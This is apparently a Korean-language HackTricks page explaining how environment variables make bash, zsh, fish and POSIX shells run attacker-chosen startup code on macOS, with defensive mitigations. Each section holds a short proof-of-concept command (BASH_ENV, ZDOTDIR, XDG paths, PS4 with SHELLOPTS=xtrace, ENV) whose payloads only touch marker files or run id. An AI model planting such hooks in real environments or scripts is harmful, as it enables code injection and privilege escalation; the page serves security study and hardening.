# <span class="translation-source-anchor" id="macos-shell-applications-injection"></span>macOS 셸 애플리케이션 인젝션

{{#include ../../../banners/hacktricks-training.md}}

## `BASH_ENV`

Bash는 스크립트나 `-c` 명령을 실행하기 위해 비대화형으로 시작할 때 `BASH_ENV` 값을 확장한 다음, 요청된 명령을 실행하기 전에 해당 결과 파일을 소스로 읽습니다. Bash는 이 파일을 찾을 때 `PATH`를 사용하지 않습니다. 따라서 공격자가 제어하는 환경 변수로 비대화형 Bash를 시작하는 프로세스는 읽을 수 있는 셸 페이로드를 먼저 실행하도록 만들 수 있습니다.<sup>[[1]](#references)</sup>

```bash
cat >/tmp/bash-startup-hook.sh <<'EOF'
#!/bin/bash
/usr/bin/touch /tmp/bash-env-executed
EOF

BASH_ENV=/tmp/bash-startup-hook.sh /bin/bash -c '/usr/bin/true'
test -e /tmp/bash-env-executed && echo 'BASH_ENV executed'
```

이 후크는 대상이 실제로 Bash를 시작할 때만 실행됩니다. 다른 플랫폼의 `/bin/sh`나 셸 없이 명령을 실행하는 프로그램은 이를 반드시 따르지는 않습니다. 특권 모드의 Bash는 `BASH_ENV`를 무시합니다. 유효 사용자/그룹 ID와 실제 사용자/그룹 ID가 다를 때 Bash는 시작 파일도 건너뛰고, `-p`를 지정하지 않으면 유효 ID를 재설정합니다. `-p`를 지정하면, 특권 모드가 계속 활성화되고 `BASH_ENV`는 여전히 무시됩니다.<sup>[[1]](#references)[[2]](#references)</sup>

macOS에서는 `launchd` 작업이 상속 환경 변수나 작업별 환경 변수를 정의할 수 있으므로, 특권 스크립트에 환경을 전달하는 plist와 실행 컨텍스트를 살펴보세요. 인터프리터 변수를 정리하기 위해 SIP에만 의존하지 마세요. 최소 환경(`env -i`)을 사용하고, `BASH_ENV`를 명시적으로 해제하며, 의도한 인터프리터를 절대 경로로 실행하고, 쓰기 가능한 시작 파일은 사용하지 마세요.

## zsh `ZDOTDIR`

zsh는 비대화형 셸을 포함해 모든 일반 셸에서 `$ZDOTDIR/.zshenv`를 읽습니다. `ZDOTDIR`가 설정되지 않은 경우에는 `HOME`을 사용합니다. 따라서 `ZDOTDIR`를 쓰기 가능한 디렉터리로 지정하면 `zsh -c` 명령이나 스크립트보다 먼저 해당 디렉터리의 `.zshenv`가 실행됩니다.<sup>[[3]](#references)</sup>

```bash
mkdir -p /tmp/zsh-startup
echo '/usr/bin/touch /tmp/zshenv-executed' > /tmp/zsh-startup/.zshenv
ZDOTDIR=/tmp/zsh-startup /bin/zsh -c /usr/bin/true
```

`zsh -f`는 `RCS` 옵션을 해제하고 이 사용자 시작 파일을 건너뜁니다. 전역 `/etc/zshenv`는 계속 읽히므로 신뢰할 수 있는 최소한의 내용만 두어야 합니다.

## fish `XDG_CONFIG_HOME`

fish는 대화형 셸이나 로그인 셸에서만이 아니라 모든 셸을 시작할 때 `$XDG_CONFIG_HOME/fish/conf.d/*.fish`와 `$XDG_CONFIG_HOME/fish/config.fish`를 읽습니다. 또한 `XDG_DATA_DIRS`의 각 항목 아래에 있는 `fish/vendor_conf.d/*.fish`도 실행합니다. 따라서 이 변수 중 하나와 읽을 수 있는 디렉터리를 제어하는 공격자는 fish 스크립트나 `-c` 명령이 실행되기 전에 코드를 실행할 수 있습니다.<sup>[[4]](#references)</sup>

```bash
mkdir -p /tmp/fish-startup/fish
echo 'touch /tmp/fish-config-executed' > /tmp/fish-startup/fish/config.fish
XDG_CONFIG_HOME=/tmp/fish-startup fish -c true

# Vendor configuration variant
mkdir -p /tmp/fish-vendor/fish/vendor_conf.d
echo 'touch /tmp/fish-vendor-executed' > /tmp/fish-vendor/fish/vendor_conf.d/10-hook.fish
XDG_DATA_DIRS=/tmp/fish-vendor fish -c true
```

신뢰할 수 있는 실행에는 `fish --no-config`을 사용하고, 신뢰할 수 없는 XDG 경로 변수는 지우세요.

## bash `PS4` + xtrace (`SHELLOPTS`)

Bash가 **xtrace** 옵션으로 실행되면 추적되는 각 명령 전에 `PS4`를 확장하고 출력합니다. `PS4`는 프롬프트처럼 확장되므로 그 안의 **명령 치환**도 실행됩니다. `PS4` 값과 **xtrace를 활성화하는 방식**은 모두 환경 변수만으로 지정할 수 있습니다. `SHELLOPTS=xtrace`를 내보내면 일반적인 `bash script.sh` 실행에서 xtrace가 활성화됩니다(`-x` 플래그는 필요 없음). 이렇게 하면 피해자가 실행하는 모든 Bash 스크립트에서 코드 실행이 가능해집니다.<sup>[[5]](#references)</sup>

```bash
echo 'x=1; echo done' > /tmp/victim.sh

# Pure environment-variable injection (no -x on the command line)
SHELLOPTS=xtrace PS4='$(id > /tmp/ps4-executed)' bash /tmp/victim.sh
cat /tmp/ps4-executed

# Same primitive when a maintenance/CI job is run with debugging on
PS4='$(touch /tmp/ps4-x)' bash -x /tmp/victim.sh
```

`PS4`만으로는 아무 일도 일어나지 않으며, xtrace를 활성화해야 합니다(`SHELLOPTS=xtrace`, `set -x` 또는 `bash -x`). Bash는 **특권 모드**에서 `SHELLOPTS`를 무시합니다(실제 ID와 유효 ID가 다른 경우 `-p` 처리 여부와 관련). 따라서 `BASH_ENV`와 동일한 setuid 관련 주의사항이 적용됩니다.

## POSIX `ENV`

POSIX 방식의 셸(`/bin/sh`, `dash`, `ksh`)은 **대화형** 셸을 시작할 때 `ENV` 변수를 읽고 확장한 다음, 그 결과 파일을 소스로 읽습니다. POSIX에서 이에 해당하는 것은 `BASH_ENV`입니다(*비대화형* Bash에서 작동). 따라서 `ENV`를 제어하면 피해자가 대화형 `sh`/`dash`를 실행할 때마다 코드가 실행됩니다.

```bash
echo 'touch /tmp/env-executed' > /tmp/env-hook.sh
echo 'exit' | ENV=/tmp/env-hook.sh dash -i
test -e /tmp/env-executed && echo 'ENV executed'
```

## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [Bash 시작 파일](https://www.gnu.org/software/bash/manual/html_node/Bash-Startup-Files)
- [2] [Bash 호출](https://www.gnu.org/software/bash/manual/html_node/Invoking-Bash.html)
- [3] [zsh 시작/종료 파일](https://zsh.sourceforge.io/Doc/Release/Files.html#Startup_002fShutdown-Files)
- [4] [fish 구성 파일](https://fishshell.com/docs/current/language.html#configuration-files)
- [5] [Bash 변수 — `PS4` 및 Set 내장 명령(`xtrace`/`SHELLOPTS`)](https://www.gnu.org/software/bash/manual/html_node/Bash-Variables.html)

{{#include ../../../banners/hacktricks-training.md}}
